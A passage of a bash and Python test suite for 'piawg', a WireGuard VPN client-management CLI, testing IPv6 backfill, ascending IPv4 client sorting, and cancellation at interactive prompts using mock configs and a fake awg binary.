dbg_before=$(PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -d 2>&1 || true)
echo "$dbg_before" | grep -qF "  [INFO] 3 full-tunnel client(s) are IPv4-only (run 'piawg -sync -ipv6' to add IPv6 leak prevention)" || \
  fail "piawg -d missing expected [INFO] 3 full-tunnel client(s) hint (got: $dbg_before)"

# Case 3: piawg -sync -ipv6 -all -dry-run previews with zero file modifications
awg_sha_before=$(sha256sum "$SYNC_V6_DIR/awg0.conf" | awk '{print $1}')
phone_sha_before=$(sha256sum "$SYNC_V6_DIR/configs/phone.conf" | awk '{print $1}')
tablet_sha_before=$(sha256sum "$SYNC_V6_DIR/configs/tablet.conf" | awk '{print $1}')
dry_out=$(PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -sync -dry-run -ipv6 -all 2>&1)
echo "$dry_out" | grep -q "\[dry-run\] Would add IPv6 (fd42:1234:5678::2/128, ::/0) to phone" || fail "dry-run missing phone preview: $dry_out"
echo "$dry_out" | grep -q "\[SKIP\] splitclient (split-tunnel)" || fail "dry-run did not skip splitclient: $dry_out"
echo "$dry_out" | grep -q "\[SKIP\] dualclient (already has IPv6)" || fail "dry-run did not skip dualclient: $dry_out"
echo "$dry_out" | grep -q "Dry-run complete: 3 client(s) would be updated, 2 skipped." || fail "dry-run summary mismatch: $dry_out"
[[ "$(sha256sum "$SYNC_V6_DIR/awg0.conf" | awk '{print $1}')" == "$awg_sha_before" ]] || fail "dry-run modified awg0.conf"
[[ "$(sha256sum "$SYNC_V6_DIR/configs/phone.conf" | awk '{print $1}')" == "$phone_sha_before" ]] || fail "dry-run modified phone.conf"
[[ "$(sha256sum "$SYNC_V6_DIR/configs/tablet.conf" | awk '{print $1}')" == "$tablet_sha_before" ]] || fail "dry-run modified tablet.conf"

# Case 4: piawg -sync -ipv6 <client> upgrades single client, leaves Endpoint/MTU/obfs/keys/PSK untouched, updates export copy
single_out=$(PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -sync -ipv6 phone 2>&1)
echo "$single_out" | grep -q "Updated phone" || fail "single sync -ipv6 phone failed: $single_out"
grep -q '^Address = 10.8.9.2/32, fd42:1234:5678::2/128$' "$SYNC_V6_DIR/configs/phone.conf" || fail "phone.conf Address missing IPv6"
grep -q '^AllowedIPs = 0.0.0.0/0, ::/0$' "$SYNC_V6_DIR/configs/phone.conf" || fail "phone.conf AllowedIPs missing ::/0"
grep -q '^Address = 10.8.9.2/32, fd42:1234:5678::2/128$' "$SYNC_V6_EXPORT/phone.conf" || fail "exported phone.conf not updated with IPv6"
grep -q '^AllowedIPs = 10.8.9.2/32, fd42:1234:5678::2/128$' "$SYNC_V6_DIR/awg0.conf" || fail "awg0.conf phone AllowedIPs missing IPv6"
grep -q '^Endpoint = custom-ep.example.net:9999$' "$SYNC_V6_DIR/configs/phone.conf" || fail "sync -ipv6 unexpectedly modified Endpoint"
grep -q '^MTU = 1380$' "$SYNC_V6_DIR/configs/phone.conf" || fail "sync -ipv6 unexpectedly modified MTU"
[[ "$(awk -F' = ' '/^PrivateKey = /{print $2}' "$SYNC_V6_DIR/configs/phone.conf")" == "$phone_priv_before" ]] || fail "sync -ipv6 modified PrivateKey"
[[ "$(awk -F' = ' '/^PresharedKey = /{print $2}' "$SYNC_V6_DIR/configs/phone.conf")" == "$phone_psk_before" ]] || fail "sync -ipv6 modified PresharedKey"
[[ "$(awk -F' = ' '/^Jc = /{print $2}' "$SYNC_V6_DIR/configs/phone.conf")" == "$phone_jc_before" ]] || fail "sync -ipv6 modified Jc obfs param"

# Client literally named 'all' works cleanly with piawg -sync -ipv6 all
all_name_out=$(PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -sync -ipv6 all 2>&1)
echo "$all_name_out" | grep -q "Updated all" || fail "sync -ipv6 all (literal client name) failed: $all_name_out"
grep -q '^Address = 10.8.9.3/32, fd42:1234:5678::3/128$' "$SYNC_V6_DIR/configs/all.conf" || fail "all.conf Address missing IPv6"
grep -q '^AllowedIPs = 10.8.9.3/32, fd42:1234:5678::3/128$' "$SYNC_V6_DIR/awg0.conf" || fail "awg0.conf 'all' AllowedIPs missing IPv6"
# tablet should still NOT be upgraded yet (proving 'all' targeted only the client named 'all')
! grep -q 'fd42:1234:5678::4/128' "$SYNC_V6_DIR/configs/tablet.conf" || fail "'piawg -sync -ipv6 all' unexpectedly upgraded other clients"

# Case 5: piawg -sync -ipv6 -all -y upgrades remaining disabled full-tunnel client (tablet), preserves #[disabled] prefix, skips split-tunnel, idempotent on 2nd run
all_flag_out=$(PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -sync -ipv6 -all -y 2>&1)
echo "$all_flag_out" | grep -q "\[SKIP\] phone (already has IPv6)" || fail "sync -ipv6 -all did not skip phone: $all_flag_out"
echo "$all_flag_out" | grep -q "\[SKIP\] all (already has IPv6)" || fail "sync -ipv6 -all did not skip 'all': $all_flag_out"
echo "$all_flag_out" | grep -q "Updated tablet (disabled)" || fail "sync -ipv6 -all did not upgrade disabled tablet: $all_flag_out"
echo "$all_flag_out" | grep -q "\[SKIP\] splitclient (split-tunnel)" || fail "sync -ipv6 -all did not skip splitclient: $all_flag_out"
grep -q '^Address = 10.8.9.4/32, fd42:1234:5678::4/128$' "$SYNC_V6_DIR/configs/tablet.conf" || fail "tablet.conf Address missing IPv6"
grep -q '^AllowedIPs = 0.0.0.0/0, ::/0$' "$SYNC_V6_DIR/configs/tablet.conf" || fail "tablet.conf AllowedIPs missing ::/0"
grep -q '^#\[disabled\] AllowedIPs = 10.8.9.4/32, fd42:1234:5678::4/128$' "$SYNC_V6_DIR/awg0.conf" || fail "awg0.conf did not preserve #[disabled] prefix for tablet"
! grep -q '::/0' "$SYNC_V6_DIR/configs/splitclient.conf" || fail "splitclient.conf was unexpectedly given ::/0"

# Verify piawg -on still cleanly re-enables the upgraded disabled peer
PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -on tablet -y >/dev/null
grep -q '^AllowedIPs = 10.8.9.4/32, fd42:1234:5678::4/128$' "$SYNC_V6_DIR/awg0.conf" || fail "piawg -on failed to re-enable IPv6-upgraded tablet"

# Second run is idempotent (0 updated, 5 skipped)
idem_out=$(PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -sync -ipv6 -all -y 2>&1)
echo "$idem_out" | grep -q "IPv6 backfill complete: 0 client(s) updated, 5 skipped." || fail "sync -ipv6 -all second run not idempotent: $idem_out"

# Case 6: piawg -d omits [INFO] IPv4-only hint once all eligible clients are upgraded
dbg_after=$(PIAWG_DIR="$SYNC_V6_DIR" "$PIAWG_BIN" -d 2>&1 || true)
! echo "$dbg_after" | grep -q "full-tunnel client(s) are IPv4-only" || \
  fail "piawg -d still printed IPv4-only [INFO] hint after all eligible clients were upgraded (got: $dbg_after)"

pass "[CLI/Sync] Backfill IPv6 via -sync -ipv6 across single/all/disabled/split-tunnel peers and -dry-run"

# 40. Standardized ascending IPv4 sorting across all client lists, selectors, -sync -ipv6 & -stat views
SORT_DIR="$TMP_ROOT/sort_ipv4_dir"
mkdir -p "$SORT_DIR/configs" "$SORT_DIR/keys"
chmod 700 "$SORT_DIR/configs" "$SORT_DIR/keys"

cat > "$SORT_DIR/setupVars.conf" << 'EOF'
PIAWG_HOST=vpn.sort.example.com
PIAWG_PORT=51820
PIAWG_SUBNET=10.125.33.0/24
PIAWG_MTU=1420
PIAWG_DNS=1.1.1.1
PIAWG_IFACE=awg0
PIAWG_IPV6_BLOCK=1
EOF

# Deliberately out-of-order peers in awg0.conf (.10, .2, .12[disabled], .3, .4[disabled])
# and non-alphabetical names to catch file-order, alphabetical, lexicographical (.10 < .2), and byte-desc sorting.
cat > "$SORT_DIR/awg0.conf" << 'EOF'
[Interface]
PrivateKey = c2VydmVyX3ByaXZfa2V5XzAwMDAwMDAwMDAwMDAwMDA=
Address = 10.125.33.1/24, fd42:9999:1111::1/64
ListenPort = 51820
MTU = 1420

### begin alpha_ten ###
[Peer]
PublicKey = UHVibGljS2V5X2FscGhhX3Rlbl8wMDAwMDAwMDAwMDA=
AllowedIPs = 10.125.33.10/32
### end alpha_ten ###

### begin zulu_two ###
[Peer]
PublicKey = UHVibGljS2V5X3p1bHVfdHdvXzAwMDAwMDAwMDAwMDA=
AllowedIPs = 10.125.33.2/32
### end zulu_two ###

#[disabled] ### begin dis_twelve ###
#[disabled] [Peer]
#[disabled] PublicKey = UHVibGljS2V5X2Rpc190d2VsdmVfMDAwMDAwMDAwMDA=
#[disabled] AllowedIPs = 10.125.33.12/32
#[disabled] ### end dis_twelve ###

### begin mike_three ###
[Peer]
PublicKey = UHVibGljS2V5X21pa2VfdGhyZWVfMDAwMDAwMDAwMDA=
AllowedIPs = 10.125.33.3/32
### end mike_three ###

#[disabled] ### begin dis_four ###
#[disabled] [Peer]
#[disabled] PublicKey = UHVibGljS2V5X2Rpc19mb3VyXzAwMDAwMDAwMDAwMDA=
#[disabled] AllowedIPs = 10.125.33.4/32
#[disabled] ### end dis_four ###
EOF
chmod 600 "$SORT_DIR/awg0.conf"

for spec in \
  "alpha_ten:10.125.33.10" \
  "zulu_two:10.125.33.2" \
  "dis_twelve:10.125.33.12" \
  "mike_three:10.125.33.3" \
  "dis_four:10.125.33.4"; do
  cname="${spec%%:*}"
  cip="${spec#*:}"
  cat > "$SORT_DIR/configs/${cname}.conf" << EOF
[Interface]
PrivateKey = Y2xpZW50X3ByaXZfa2V5XzAwMDAwMDAwMDAwMDAwMDA=
Address = ${cip}/32
DNS = 1.1.1.1

[Peer]
PublicKey = c2VydmVyX3B1Yl9rZXlfMDAwMDAwMDAwMDAwMDAwMDA=
Endpoint = vpn.sort.example.com:51820
AllowedIPs = 0.0.0.0/0
EOF
  chmod 600 "$SORT_DIR/configs/${cname}.conf"
done

# Fake awg reporting enabled peers in reverse IP order (.10, .3, .2) with .10 having the highest bytes
SORT_AWG="$TMP_ROOT/sort_awg"
cat > "$SORT_AWG" << 'EOF'
#!/usr/bin/env bash
if [[ "$1" == "show" && "$3" == "dump" ]]; then
  printf 'srvpriv\tsrvpub\t51820\toff\n'
  printf 'UHVibGljS2V5X2FscGhhX3Rlbl8wMDAwMDAwMDAwMDA=\t(none)\t203.0.113.10:51820\t10.125.33.10/32\t1700000000\t100000000\t500000000\t25\n'
  printf 'UHVibGljS2V5X21pa2VfdGhyZWVfMDAwMDAwMDAwMDA=\t(none)\t203.0.113.3:51820\t10.125.33.3/32\t1700000000\t20000000\t100000000\t25\n'
  printf 'UHVibGljS2V5X3p1bHVfdHdvXzAwMDAwMDAwMDAwMDA=\t(none)\t203.0.113.2:51820\t10.125.33.2/32\t1700000000\t1000000\t2000000\t25\n'
  exit 0
fi
if [[ "$1" == "show" && "$3" == "transfer" ]]; then
  printf 'UHVibGljS2V5X2FscGhhX3Rlbl8wMDAwMDAwMDAwMDA=\t100000000\t500000000\n'
  printf 'UHVibGljS2V5X21pa2VfdGhyZWVfMDAwMDAwMDAwMDA=\t20000000\t100000000\n'
  printf 'UHVibGljS2V5X3p1bHVfdHdvXzAwMDAwMDAwMDAwMDA=\t1000000\t2000000\n'
  exit 0
fi
if [[ "$1" == "show" && "$3" == "latest-handshakes" ]]; then
  printf 'UHVibGljS2V5X2FscGhhX3Rlbl8wMDAwMDAwMDAwMDA=\t1700000000\n'
  printf 'UHVibGljS2V5X21pa2VfdGhyZWVfMDAwMDAwMDAwMDA=\t1700000000\n'
  printf 'UHVibGljS2V5X3p1bHVfdHdvXzAwMDAwMDAwMDAwMDA=\t1700000000\n'
  exit 0
fi
exit 0
EOF
chmod +x "$SORT_AWG"

sort_c_out=$(PIAWG_DIR="$SORT_DIR" REAL_AWG="$SORT_AWG" "$PIAWG_BIN" -c)
sort_l_out=$(PIAWG_DIR="$SORT_DIR" "$PIAWG_BIN" -l)
sort_off_v_out=$(PIAWG_DIR="$SORT_DIR" "$PIAWG_BIN" -off -v)
sort_on_v_out=$(PIAWG_DIR="$SORT_DIR" "$PIAWG_BIN" -on -v)
_run_sort_pty_menu() {
  python3 - "$PIAWG_BIN" "$SORT_DIR" "$@" << 'PY'
import os, pty, select, subprocess, sys, time
piawg, sort_dir, *args = sys.argv[1:]
env = os.environ.copy()
env["PIAWG_DIR"] = sort_dir
env["PIAWG_NO_SUDO"] = "1"
env["PIAWG_SKIP_SYNC"] = "1"
m_fd, s_fd = pty.openpty()
proc = subprocess.Popen([piawg] + args, stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True)
os.close(s_fd)
buf = b""
sent = False
deadline = time.monotonic() + 8.0
while time.monotonic() < deadline:
    r, _, _ = select.select([m_fd], [], [], 0.1)
    if r:
        try:
            chunk = os.read(m_fd, 4096)
        except OSError:
            break
        if not chunk:
            break
        buf += chunk
        if not sent and b"cancel" in buf.lower():
            os.write(m_fd, b"\n")
            sent = True
    elif proc.poll() is not None:
        break
os.close(m_fd)
proc.wait(timeout=5)
sys.stdout.write(buf.decode("utf-8", errors="replace"))
PY
}
sort_qr_menu=$(_run_sort_pty_menu -qr)
sort_s_menu=$(_run_sort_pty_menu -s)
sort_r_menu=$(_run_sort_pty_menu -r)
sort_off_menu=$(_run_sort_pty_menu -off)
sort_on_menu=$(_run_sort_pty_menu -on)
sort_v6_menu=$(_run_sort_pty_menu -sync -ipv6)
sort_v6_dry=$(PIAWG_DIR="$SORT_DIR" "$PIAWG_BIN" -sync -ipv6 -all -dry-run 2>&1)
sort_stat_out=$(NO_COLOR=1 PIAWG_DIR="$SORT_DIR" REAL_AWG="$SORT_AWG" "$PIAWG_BIN" -stat)
sort_live_out=$(NO_COLOR=1 PIAWG_STAT_LIVE_FRAMES=1 PIAWG_DIR="$SORT_DIR" REAL_AWG="$SORT_AWG" "$PIAWG_BIN" -stat -live)

python3 - \
  "$sort_c_out" "$sort_l_out" "$sort_off_v_out" "$sort_on_v_out" \
  "$sort_qr_menu" "$sort_s_menu" "$sort_r_menu" "$sort_off_menu" "$sort_on_menu" \
  "$sort_v6_menu" "$sort_v6_dry" "$sort_stat_out" "$sort_live_out" << 'PY' || fail "ascending IPv4 sort verification failed"
import re, sys

(
    c_out, l_out, off_v_out, on_v_out,
    qr_menu, s_menu, r_menu, off_menu, on_menu,
    v6_menu, v6_dry, stat_out, live_out
) = sys.argv[1:14]

def assert_order(label, text, expected):
    positions = []
    for item in expected:
        idx = text.find(item)
        assert idx != -1, f"{label}: missing expected entry {item!r}\n---\n{text}"
        positions.append((idx, item))
    actual = [item for _, item in sorted(positions)]
    assert actual == expected, f"{label}: expected order {expected}, got {actual}\n---\n{text}"

enabled_exp = ["zulu_two", "mike_three", "alpha_ten"]
disabled_exp = ["dis_four", "dis_twelve"]
all_exp = ["zulu_two", "mike_three", "dis_four", "alpha_ten", "dis_twelve"]

# -c: enabled table and disabled section
c_parts = c_out.split("::: Disabled clients :::")
assert len(c_parts) == 2, f"-c missing Disabled clients header:\n{c_out}"
assert_order("-c enabled", c_parts[0], enabled_exp)
assert_order("-c disabled", c_parts[1], disabled_exp)

# -l: enabled table and disabled section
l_parts = l_out.split("::: Disabled clients :::")
assert len(l_parts) == 2, f"-l missing Disabled clients header:\n{l_out}"
assert_order("-l enabled", l_parts[0], enabled_exp)
assert_order("-l disabled", l_parts[1], disabled_exp)

# -off -v and -on -v: disabled clients in ascending IPv4 order
assert off_v_out.splitlines() == disabled_exp, f"-off -v expected {disabled_exp}, got {off_v_out.splitlines()}"
assert on_v_out.splitlines() == disabled_exp, f"-on -v expected {disabled_exp}, got {on_v_out.splitlines()}"

# Interactive menus (-qr, -s, -r: all; -off: enabled only; -on: disabled only)
for lbl, menu in [("-qr menu", qr_menu), ("-s menu", s_menu), ("-r menu", r_menu)]:
    numbered = [f"  {i+1}) {name}" for i, name in enumerate(all_exp)]
    assert_order(lbl, menu, numbered)

assert_order("-off menu", off_menu, [f"  {i+1}) {name}" for i, name in enumerate(enabled_exp)])
for d in disabled_exp:
    assert d not in off_menu, f"-off menu unexpectedly included disabled client {d}"

assert_order("-on menu", on_menu, [f"  {i+1}) {name}" for i, name in enumerate(disabled_exp)])
for e in enabled_exp:
    assert e not in on_menu, f"-on menu unexpectedly included enabled client {e}"

# -sync -ipv6 interactive menu and -all -dry-run
assert_order("-sync -ipv6 menu", v6_menu, [
    "  1) zulu_two (10.125.33.2)",
    "  2) mike_three (10.125.33.3)",
    "  3) dis_four (10.125.33.4) [disabled]",
    "  4) alpha_ten (10.125.33.10)",
    "  5) dis_twelve (10.125.33.12) [disabled]",
])
assert_order("-sync -ipv6 -all -dry-run", v6_dry, [
    "to zulu_two (enabled)",
    "to mike_three (enabled)",
    "to dis_four (disabled)",
    "to alpha_ten (enabled)",
    "to dis_twelve (disabled)",
])

# -stat summary and -stat -live: ascending IPv4 (NOT traffic-descending)
stat_names = [m.group(1) for l in stat_out.splitlines() for m in [re.match(r"^(\S+)\s+Down\s+", l)] if m and m.group(1) != "TOTAL"]
assert stat_names == all_exp, f"-stat summary expected {all_exp}, got {stat_names}\n---\n{stat_out}"

live_names = [
    m.group(1)
    for l in live_out.splitlines()
    for m in [re.match(r"^(zulu_two|mike_three|dis_four|alpha_ten|dis_twelve)\s+", l)]
    if m
]
assert live_names == all_exp, f"-stat -live expected {all_exp}, got {live_names}\n---\n{live_out}"
PY

# Verify peers without an active IPv4 address are placed at the bottom sorted alphabetically by name
cat >> "$SORT_DIR/awg0.conf" << 'EOF'

### begin noip_z ###
[Peer]
PublicKey = UHVibGljS2V5X25vaXBfel8wMDAwMDAwMDAwMDAwMDA=
### end noip_z ###

### begin noip_a ###
[Peer]
PublicKey = UHVibGljS2V5X25vaXBfYV8wMDAwMDAwMDAwMDAwMDA=
### end noip_a ###
EOF

noip_stat_out=$(NO_COLOR=1 PIAWG_DIR="$SORT_DIR" REAL_AWG="$SORT_AWG" "$PIAWG_BIN" -stat)
noip_l_out=$(PIAWG_DIR="$SORT_DIR" "$PIAWG_BIN" -l)
python3 - "$noip_stat_out" "$noip_l_out" << 'PY' || fail "no-IPv4 bottom alphabetical fallback check failed"
import re, sys

stat_out, l_out = sys.argv[1:3]
stat_names = [m.group(1) for l in stat_out.splitlines() for m in [re.match(r"^(\S+)\s+Down\s+", l)] if m and m.group(1) != "TOTAL"]
expected_stat = ["zulu_two", "mike_three", "dis_four", "alpha_ten", "dis_twelve", "noip_a", "noip_z"]
assert stat_names == expected_stat, f"-stat no-IPv4 fallback expected {expected_stat}, got {stat_names}"

l_enabled = l_out.split("::: Disabled clients :::")[0]
positions = [l_enabled.find(n) for n in ["zulu_two", "mike_three", "alpha_ten", "noip_a", "noip_z"]]
assert all(p != -1 for p in positions) and positions == sorted(positions), f"-l no-IPv4 fallback order wrong:\n{l_enabled}"
PY

pass "[CLI/Sort] Sort clients by ascending numeric IPv4 across all commands, menus, and -stat views"

# 41. UI/Menu: universal empty-Enter/EOF cancel, [y/N] safety alignment, q rejection & interactive main menu
UX_DIR="$TMP_ROOT/ux_v180"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$UX_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="51820" PIAWG_IPV6_BLOCK=1 REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
sed -i 's|^Address = 10\.8\.1\.1/24$|Address = 10.8.1.1/24, fd42:1234:5678::1/64|' "$UX_DIR/awg0.conf"
PIAWG_DIR="$UX_DIR" "$PIAWG_BIN" -a uxc1 -ipv4 -y >/dev/null
PIAWG_DIR="$UX_DIR" "$PIAWG_BIN" -a uxc2 -ipv4 -y >/dev/null
PIAWG_DIR="$UX_DIR" "$PIAWG_BIN" -a uxc3 -y >/dev/null
PIAWG_DIR="$UX_DIR" "$PIAWG_BIN" -off uxc3 -y >/dev/null
PIAWG_DIR="$UX_DIR" "$PIAWG_BIN" -bk >/dev/null

# Snapshot directory state before cancel tests to assert zero file mutations
ux_snapshot() {
  python3 - "$UX_DIR" << 'PY'
import hashlib, os, sys
root = sys.argv[1]
items = []
for dp, dn, fn in os.walk(root):
    dn.sort()
    fn.sort()
    for f in fn:
        if f == ".piawg.lock":
            continue
        p = os.path.join(dp, f)
        h = hashlib.sha256(open(p, "rb").read()).hexdigest()
        items.append(f"{os.path.relpath(p, root)}:{h}")
print("\n".join(items))
PY
}
ux_snap_before="$(ux_snapshot)"

# 36a. Non-TTY omitted target fails with exit 1 (M-5); real-PTY empty Enter & Ctrl+D EOF cancel cleanly (exit 0) for -qr, -s, -r, -off, -on, -sync -ipv6
for subcmd in "-qr" "-s" "-r" "-off" "-on" "-sync -ipv6"; do
  rc_nt=0
  # shellcheck disable=SC2086
  out_eof=$(PIAWG_DIR="$UX_DIR" "$PIAWG_BIN" $subcmd </dev/null 2>&1) || rc_nt=$?
  (( rc_nt == 1 )) || fail "non-TTY 'piawg $subcmd' without target should exit 1 (got rc=$rc_nt): $out_eof"
done
python3 - "$PIAWG_BIN" "$UX_DIR" "$MOCK_AWG" << 'PY' || fail "PTY empty Enter / EOF cancel checks for -qr, -s, -r, -off, -on, -sync -ipv6 failed"
import os, pty, select, subprocess, sys, time
piawg, ux_dir, mock_awg = sys.argv[1:4]
env = os.environ.copy()
env.update({"PIAWG_DIR": ux_dir, "PIAWG_NO_SUDO": "1", "PIAWG_SKIP_SYNC": "1", "REAL_AWG": mock_awg})
for args in (["-qr"], ["-s"], ["-r"], ["-off"], ["-on"], ["-sync", "-ipv6"]):
    for label, send_bytes in (("enter", b"\r"), ("eof", b"\x04")):
        m_fd, s_fd = pty.openpty()
        proc = subprocess.Popen([piawg] + args, stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True)
        os.close(s_fd)
        buf = b""
        sent = False
        deadline = time.monotonic() + 8.0
        while time.monotonic() < deadline:
            r, _, _ = select.select([m_fd], [], [], 0.1)
            if r:
                try:
                    chunk = os.read(m_fd, 4096)
                except OSError:
                    break
                if not chunk:
                    break
                buf += chunk
                if not sent and b"cancel" in buf.lower():
                    os.write(m_fd, send_bytes)
                    sent = True
            elif proc.poll() is not None:
                break
        os.close(m_fd)
        rc = proc.wait(timeout=5)
        text = buf.decode("utf-8", errors="replace")
        assert rc == 0 and "::: Cancelled." in text, f"PTY {label} on {args} failed: rc={rc}\n{text}"
PY

# 36b. Real-PTY empty Enter & Ctrl+D EOF cancellation (exit 0) for -a, -rs, -obfs, plus explicit 'q' rejection on -rs, -obfs, -sync -ipv6
python3 - "$PIAWG_BIN" "$UX_DIR" "$MOCK_AWG" << 'PY' || fail "PTY cancel/rejection checks for -a, -rs, -obfs, -sync -ipv6 failed"
import os, pty, select, subprocess, sys, time

piawg, ux_dir, mock_awg = sys.argv[1:4]
env = os.environ.copy()
env["PIAWG_DIR"] = ux_dir
env["PIAWG_NO_SUDO"] = "1"
env["PIAWG_SKIP_SYNC"] = "1"
env["REAL_AWG"] = mock_awg

def run_pty_once(args, wait_for, send_bytes):
    m_fd, s_fd = pty.openpty()
    proc = subprocess.Popen(
        [piawg] + args,
        stdin=s_fd, stdout=s_fd, stderr=s_fd,
        env=env, close_fds=True, start_new_session=True,
    )
    os.close(s_fd)
    buf = b""
    sent = False
    deadline = time.monotonic() + 8.0
    try:
        while time.monotonic() < deadline:
            r, _, _ = select.select([m_fd], [], [], 0.1)
            if r:
                try:
                    chunk = os.read(m_fd, 4096)
                except OSError:
                    break
                if not chunk:
                    break
                buf += chunk
                if not sent and wait_for in buf:
                    os.write(m_fd, send_bytes)
                    sent = True
            if proc.poll() is not None:
                while True:
                    r2, _, _ = select.select([m_fd], [], [], 0.05)
                    if not r2:
                        break
                    try:
                        c2 = os.read(m_fd, 4096)
                        if not c2:
                            break
                        buf += c2
                    except OSError:
                        break
                break
        rc = proc.wait(timeout=3)
        return rc, buf.decode("utf-8", errors="replace")
    finally:
        if proc.poll() is None:
            proc.kill()
            proc.wait(timeout=2)
        os.close(m_fd)

# -qr, -s, -r, -off, -on: PTY prompt displays '(Enter to cancel): ' and empty Enter / Ctrl+D cancels with exit 0
for args in (["-qr"], ["-s"], ["-r"], ["-off"], ["-on"]):
    rc, out = run_pty_once(args, b"(Enter to cancel): ", b"\n")
    assert rc == 0 and "::: Cancelled." in out, f"{args} PTY empty Enter failed: rc={rc}\n{out}"
    rc, out = run_pty_once(args, b"(Enter to cancel): ", b"\x04")
    assert rc == 0 and "::: Cancelled." in out, f"{args} PTY EOF failed: rc={rc}\n{out}"

# -a: empty Enter and Ctrl+D EOF -> exit 0, ::: Cancelled.
rc, out = run_pty_once(["-a"], b"Enter to cancel", b"\n")
assert rc == 0 and "::: Cancelled." in out, f"-a empty Enter failed: rc={rc}\n{out}"
rc, out = run_pty_once(["-a"], b"Enter to cancel", b"\x04")
assert rc == 0 and "::: Cancelled." in out, f"-a EOF failed: rc={rc}\n{out}"

def run_pty_retry_cancel(args, prompt_bytes, bad_bytes):
    m_fd, s_fd = pty.openpty()
    proc = subprocess.Popen(
        [piawg] + args,
        stdin=s_fd, stdout=s_fd, stderr=s_fd,
        env=env, close_fds=True, start_new_session=True,
    )
    os.close(s_fd)
    buf = b""
    stage = 0
    deadline = time.monotonic() + 8.0
    try:
        while time.monotonic() < deadline:
            r, _, _ = select.select([m_fd], [], [], 0.1)
            if r:
                try:
                    chunk = os.read(m_fd, 4096)
                except OSError:
                    break
                if not chunk:
                    break
                buf += chunk
                if stage == 0 and prompt_bytes in buf:
                    os.write(m_fd, bad_bytes)
                    stage = 1
                elif stage == 1 and buf.count(prompt_bytes) >= 2:
                    os.write(m_fd, b"\n")
                    stage = 2
            if proc.poll() is not None:
                while True:
                    r2, _, _ = select.select([m_fd], [], [], 0.05)
                    if not r2:
                        break
                    try:
                        c2 = os.read(m_fd, 4096)
                        if not c2:
                            break
                        buf += c2
                    except OSError:
                        break
                break
        rc = proc.wait(timeout=3)
        return rc, buf.decode("utf-8", errors="replace"), stage
    finally:
        if proc.poll() is None:
            proc.kill()
            proc.wait(timeout=2)
        os.close(m_fd)

# -rs: empty Enter and Ctrl+D EOF -> exit 0, ::: Restore cancelled.; 'q' -> error + re-prompt, then empty Enter cancels
rc, out = run_pty_once(["-rs"], b"Enter to cancel", b"\n")
assert rc == 0 and "::: Restore cancelled." in out, f"-rs empty Enter failed: rc={rc}\n{out}"
assert "  1) " in out and "[1]" not in out, f"-rs did not use _print_numbered_item alignment:\n{out}"
assert "or q to cancel" not in out, f"-rs prompt still mentions q: {out}"
rc, out = run_pty_once(["-rs"], b"Enter to cancel", b"\x04")
assert rc == 0 and "::: Restore cancelled." in out, f"-rs EOF failed: rc={rc}\n{out}"
rc, out, stage = run_pty_retry_cancel(["-rs"], b"Enter to cancel): ", b"q\n")
assert rc == 0 and stage == 2 and "not found" in out and "::: Restore cancelled." in out, f"-rs 'q' retry failed: rc={rc}, stage={stage}\n{out}"

# -obfs: empty Enter and Ctrl+D EOF -> exit 0, ::: Operation cancelled.; 'q' -> error + re-prompt, then empty Enter cancels
rc, out = run_pty_once(["-obfs"], b"Enter to cancel", b"\n")
assert rc == 0 and "::: Operation cancelled." in out, f"-obfs empty Enter failed: rc={rc}\n{out}"
assert "(1-3, Enter to cancel): " in out, f"-obfs prompt not parenthesized:\n{out}"
assert "or q to cancel" not in out, f"-obfs prompt still mentions q: {out}"
rc, out = run_pty_once(["-obfs"], b"Enter to cancel", b"\x04")
assert rc == 0 and "::: Operation cancelled." in out, f"-obfs EOF failed: rc={rc}\n{out}"
rc, out, stage = run_pty_retry_cancel(["-obfs"], b"Enter to cancel): ", b"q\n")
assert rc == 0 and stage == 2 and "Invalid selection" in out and "::: Operation cancelled." in out, f"-obfs 'q' retry failed: rc={rc}, stage={stage}\n{out}"

# -sync -ipv6: 'q' -> error + re-prompt, then empty Enter cancels
rc, out, stage = run_pty_retry_cancel(["-sync", "-ipv6"], b"Enter to cancel): ", b"q\n")
assert rc == 0 and stage == 2 and "Invalid selection" in out and "::: Cancelled." in out, f"-sync -ipv6 'q' retry failed: rc={rc}, stage={stage}\n{out}"
PY

ux_snap_after="$(ux_snapshot)"
[[ "$ux_snap_before" == "$ux_snap_after" ]] || fail "cancel/rejection tests unexpectedly mutated files in $UX_DIR"

# 36c. -off, -on, and -r [y/N] confirmation & EOF safety in real PTY (empty Enter skips, Ctrl+D EOF does not crash under set -e and preserves sync_awg; non-TTY without -y exits 1)
python3 - "$PIAWG_BIN" "$UX_DIR" "$MOCK_AWG" << 'PY' || fail "36c PTY [y/N] confirmation & EOF safety checks failed"
import os, pty, select, subprocess, sys, time
piawg, ux_dir, mock_awg = sys.argv[1:4]
env = os.environ.copy()
env.update({"PIAWG_DIR": ux_dir, "PIAWG_NO_SUDO": "1", "PIAWG_SKIP_SYNC": "1", "REAL_AWG": mock_awg})

def run_prompts(args, replies):
    m_fd, s_fd = pty.openpty()
    proc = subprocess.Popen([piawg] + args, stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True)
    os.close(s_fd)
    buf = b""
    idx = 0
    seen = 0
    deadline = time.monotonic() + 10.0
    while time.monotonic() < deadline:
        r, _, _ = select.select([m_fd], [], [], 0.1)
        if r:
            try:
                chunk = os.read(m_fd, 4096)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
            cnt = buf.count(b"[y/N]: ")
            while idx < len(replies) and cnt > seen:
                os.write(m_fd, replies[idx])
                idx += 1
                seen += 1
        elif proc.poll() is not None:
            break
    os.close(m_fd)
    rc = proc.wait(timeout=5)
    return rc, buf.decode("utf-8", errors="replace")

# -off empty Enter & Ctrl+D EOF skip uxc1
rc, out = run_prompts(["-off", "uxc1"], [b"\r"])
